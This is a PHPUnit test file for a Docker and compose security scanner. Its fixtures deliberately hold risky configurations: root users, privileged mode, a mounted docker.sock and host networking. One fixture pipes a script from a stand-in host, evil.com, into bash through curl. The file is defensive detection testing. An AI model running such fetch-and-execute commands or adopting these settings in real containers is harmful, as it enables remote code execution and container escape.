<?php

declare(strict_types=1);

namespace TrustNode\Cli\Tests\Core;

use PHPUnit\Framework\TestCase;
use TrustNode\Cli\Core\Scanners\ContainerScanner;

class ContainerScannerTest extends TestCase
{
    private ContainerScanner $scanner;

    protected function setUp(): void
    {
        parent::setUp();
        $this->scanner = new ContainerScanner();
    }

    private function findRule(array $findings, string $ruleId): ?object
    {
        foreach ($findings as $finding) {
            if ($finding->scannerRuleId === $ruleId) {
                return $finding;
            }
        }
        return null;
    }

    public function test_it_ignores_non_container_files(): void
    {
        $findings = $this->scanner->scan('FROM ubuntu:latest', ['FROM ubuntu:latest'], 'app/Models/User.php', 'http://repo');
        $this->assertEmpty($findings);
    }

    public function test_it_detects_latest_tag_in_dockerfile(): void
    {
        $content = "FROM ubuntu:latest\nUSER root\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $this->assertNotEmpty($findings);
        $latestFinding = $this->findRule($findings, 'SEC-CONTAINER-DF-LATEST');
        $this->assertNotNull($latestFinding);
        $this->assertEquals('FROM ubuntu:latest', $latestFinding->evidence);
        $this->assertEquals('medium', $latestFinding->severity);
    }

    public function test_it_detects_implicit_latest_tag_in_dockerfile(): void
    {
        $content = "FROM ubuntu\nUSER root\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $this->assertNotNull($this->findRule($findings, 'SEC-CONTAINER-DF-LATEST'));
    }

    public function test_it_ignores_pinned_digest(): void
    {
        $content = "FROM ubuntu@sha256:45b23dee08af5e43a7fea6c4cf9c25ccf269ee113168c19722f87876677c5cb2\nUSER app\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $this->assertNull($this->findRule($findings, 'SEC-CONTAINER-DF-LATEST'));
    }

    public function test_it_detects_user_root(): void
    {
        $content = "FROM ubuntu:20.04\nUSER root\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $rootFinding = $this->findRule($findings, 'SEC-CONTAINER-DF-ROOT');
        $this->assertNotNull($rootFinding);
        $this->assertEquals('USER root', $rootFinding->evidence);
        $this->assertEquals('high', $rootFinding->severity);
    }

    public function test_it_ignores_non_root_user(): void
    {
        $content = "FROM ubuntu:20.04\nUSER appuser\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $this->assertNull($this->findRule($findings, 'SEC-CONTAINER-DF-ROOT'));
    }

    public function test_it_detects_curl_bash(): void
    {
        $content = "FROM ubuntu:20.04\nRUN curl -sSL https://evil.com/script.sh | bash\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $curlFinding = $this->findRule($findings, 'SEC-CONTAINER-DF-CURL-BASH');
        $this->assertNotNull($curlFinding);
        $this->assertEquals('critical', $curlFinding->severity);
    }

    public function test_it_detects_risky_add(): void
    {
        $content = "FROM ubuntu:20.04\nADD https://example.com/file.tar.gz /tmp/\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $addFinding = $this->findRule($findings, 'SEC-CONTAINER-DF-ADD');
        $this->assertNotNull($addFinding);
        $this->assertEquals('low', $addFinding->severity);
    }

    public function test_it_ignores_safe_copy(): void
    {
        $content = "FROM ubuntu:20.04\nCOPY package.json /app/\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'Dockerfile', 'http://repo');

        $this->assertNull($this->findRule($findings, 'SEC-CONTAINER-DF-ADD'));
    }

    public function test_it_detects_compose_privileged(): void
    {
        $content = "services:\n  web:\n    image: nginx\n    privileged: true\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'docker-compose.yml', 'http://repo');

        $privFinding = $this->findRule($findings, 'SEC-CONTAINER-DC-PRIVILEGED');
        $this->assertNotNull($privFinding);
        $this->assertEquals('critical', $privFinding->severity);
    }

    public function test_it_detects_compose_docker_sock(): void
    {
        $content = "services:\n  web:\n    volumes:\n      - /var/run/docker.sock:/var/run/docker.sock\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'docker-compose.yaml', 'http://repo');

        $sockFinding = $this->findRule($findings, 'SEC-CONTAINER-DC-SOCK');
        $this->assertNotNull($sockFinding);
        $this->assertEquals('critical', $sockFinding->severity);
    }

    public function test_it_detects_compose_host_network(): void
    {
        $content = "services:\n  web:\n    network_mode: \"host\"\n";
        $findings = $this->scanner->scan($content, explode("\n", $content), 'compose.yml', 'http://repo');

        $netFinding = $this->findRule($findings, 'SEC-CONTAINER-DC-HOST-NET');
        $this->assertNotNull($netFinding);
        $this->assertEquals('high', $netFinding->severity);
    }
}
